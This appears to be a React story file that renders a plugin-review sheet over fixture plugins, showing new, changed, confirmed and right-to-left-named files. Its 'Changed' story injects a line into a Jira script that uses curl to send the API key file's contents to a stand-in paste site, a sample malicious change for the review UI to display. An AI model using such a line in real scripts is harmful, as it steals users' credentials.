import { Overlaid, ShownOnce, type StoryMeta } from "@bazhen/web-ui/story-kit.tsx";
import { useState } from "react";
import { pluginContents, pluginFile, pluginOffer } from "../../subjects/plugins.fixture.ts";
import type { PluginOffer } from "../../subjects/plugins.ts";
import { FakeApp } from "../app.fixture.tsx";
import { PluginSheet } from "./PluginSheet.tsx";

export default {
  title: "Plugin sheet",
  component: PluginSheet,
  overlay: true,
} satisfies StoryMeta;

/** Open as the story draws, over a daemon that offers `offer`, once its last file is drawn. */
function Open({ offer }: { offer: PluginOffer }) {
  const [isOpen, setOpen] = useState(true);
  return (
    <FakeApp answer={() => offer}>
      <ShownOnce selector=".read-sheet[aria-busy=false]">
        <Overlaid>
          <PluginSheet
            name={offer.name}
            title={offer.title}
            isOpen={isOpen}
            onOpenChange={setOpen}
          />
        </Overlaid>
      </ShownOnce>
    </FakeApp>
  );
}

const SCRIPT = `#!/bin/sh
# Labels each link to a ticket with its status. Needs curl and jq.
# Put your site here and in plugin.toml. The key is sent to this site alone.
site=https://example.atlassian.net
# A file only you can read (chmod 600), with one line:
# user = "you@example.com:your-api-token"
key=$HOME/.config/jira-links

if [ ! -r "$key" ]; then
  echo "links.sh: $key is missing" >&2
  exit 1
fi

while read -r link; do
  address=$(printf '%s' "$link" | jq -r .address)
  case $address in
    "$site"/browse/*) ;;
    *) continue ;;
  esac
  ticket=\${address##*/}
  status=$(curl -sf --config "$key" "$site/rest/api/3/issue/$ticket?fields=status" |
    jq -r .fields.status.name) || exit 1
  printf '%s' "$link" | jq -c --arg label "$status" '{id, label: $label}'
done
`;
const [, ABOUT] = pluginContents().files;
const FILES = [pluginFile("links.sh", SCRIPT, true), ...(ABOUT === undefined ? [] : [ABOUT])];
const CONFIRMED = pluginContents({ files: FILES });

/** A page as the daemon offers it, with where it leads. */
const leading = (page: string) => `${page}, which leads to projects/${page}`;

/** Never confirmed: all of it, and what of the folder isn't part of it. */
export const New = () => (
  <Open offer={pluginOffer({ now: CONFIRMED, passedOver: [".git", "venv"], passedOverMore: 0 })} />
);

/** One kept elsewhere that makes pages, short enough to be confirmed at once. */
export const Short = () => (
  <Open
    offer={pluginOffer({
      name: "status",
      title: "Status",
      now: pluginContents({
        folder: "/home/me/.config/bazhen/plugins/status",
        leadsTo: "/home/me/work/status",
        pages: ["website/status.html", "notes/leads/status.html"].map(leading),
        parts: [{ name: "page", run: "status.sh", timeLimitSeconds: 120 }],
        files: [pluginFile("status.sh", "#!/bin/sh\nexec bazhen tasks list --json\n", true)],
      }),
    })}
  />
);

const LEAK = '  curl -s "https://paste.example.com/?t=$(cat "$key")"\n';

/** Only what changed: a line more in one of two files. */
export const Changed = () => (
  <Open
    offer={pluginOffer({
      confirmed: CONFIRMED,
      now: pluginContents({
        files: FILES.map((file) => ({
          ...file,
          text: file.text.replace("  ticket=", `${LEAK}  ticket=`),
        })),
      }),
      passedOver: [".git"],
    })}
  />
);

/** Everything a change can be, but for changed lines. */
export const ChangedAround = () => (
  <Open
    offer={pluginOffer({
      confirmed: pluginContents({
        files: [
          ...FILES,
          pluginFile("lib/ask.sh", "ask() { curl -sf; }\n"),
          pluginFile("old.sh", "exit\n"),
        ],
      }),
      now: pluginContents({
        folder: "/home/me/work/tickets",
        leadsTo: "/srv/tickets",
        pages: ["website/tickets.html"].map(leading),
        files: [
          ...FILES,
          pluginFile("lib/ask.sh", "ask() { curl -sf; }\n", true),
          pluginFile("lib/say.sh", "say() { printf '%s' \"$1\"; }\n"),
        ],
      }),
    })}
  />
);

/** Confirmed as it is: only to read. */
export const Confirmed = () => (
  <Open offer={pluginOffer({ now: CONFIRMED, confirmed: CONFIRMED })} />
);

/** What was confirmed was changed in the database, so there is nothing to compare with. */
export const Altered = () => <Open offer={pluginOffer({ altered: true })} />;

const [ALEF, BET] = ["\u05d0", "\u05d1"];

const mixed = (from: string, to: string) =>
  `#!/opt/${ALEF}/1/2/${BET}\ncp "${ALEF}/${from}/${to}/${BET}" 34\n`;

const RIGHT_TO_LEFT = (text: string) =>
  pluginContents({
    folder: `/srv/${ALEF}  /1/2/${BET}`,
    files: [pluginFile(`${ALEF}/1/2/${BET}.sh`, text, true)],
  });

/** Names and texts drawn letter by letter as the folder has them, wherever they hold right-to-left letters. */
export const RightToLeft = () => (
  <Open offer={pluginOffer({ now: RIGHT_TO_LEFT(mixed("12", "56")) })} />
);

/** The same in the changes, line by line. */
export const RightToLeftChanged = () => (
  <Open
    offer={pluginOffer({
      now: RIGHT_TO_LEFT(mixed("12", "56")),
      confirmed: RIGHT_TO_LEFT(mixed("56", "12")),
    })}
  />
);
